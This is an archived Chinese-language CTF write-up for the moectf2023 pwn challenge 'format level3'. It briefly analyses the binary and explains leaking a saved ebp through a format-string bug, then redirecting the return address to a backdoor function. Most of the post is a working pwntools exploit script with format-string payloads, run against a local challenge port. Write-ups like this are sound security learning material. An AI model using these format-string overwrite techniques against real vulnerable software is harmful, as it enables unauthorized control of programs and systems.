---
title: moectf2023 - format level3
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/26/format_level3
published_at: '2023-09-26'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:6f482838b68c9893a98a77b3ba42500cc1817427cdc605b488e2f0d6440645e7
---

> **原文标题**：moectf2023 - format level3
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/26/format_level3>
> **发布日期**：2023-09-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`format_level3`, NX on, PIE off, Canary on, RELRO full
ghidra分析为32位程序

## 解题思路

和level2类似，存在后门，但是输入的str放到了.bss上

16字节还想把栈迁移到.bss上？直接爆了（栈上的空间本来也不够）

正解：通过ebp+4来利用ebp间接改写返回地址

## EXPLOIT

```iseeu
from pwn import *
sh = remote('localhost', 39665)

# payload 1
sh.sendline(b'3')
sh.sendline(b'%6$p')

prevEbp = int(sh.recvuntil(b'\nBut', True)[-10:], 16) # ebp -> prevEbp -> prevPrevEbp
retAddr = prevEbp + 4

# payload 2
sh.sendline(b'3')
sh.sendline(f'%{retAddr & 0xff}d%6$hhn'.encode())     # ebp -> prevEbp -> retAddr

# payload 3
sh.sendlineafter(b'ice:',b'3') # 不加after会导致所有输出全部挤在一起，原因未知
sh.sendline(f'%{0x9317}d%14$hn'.encode()) # retAddr: main -> success

# payload 4
sh.sendlineafter(b'ice:', b'4') # let it return

sh.interactive()
```

Done.
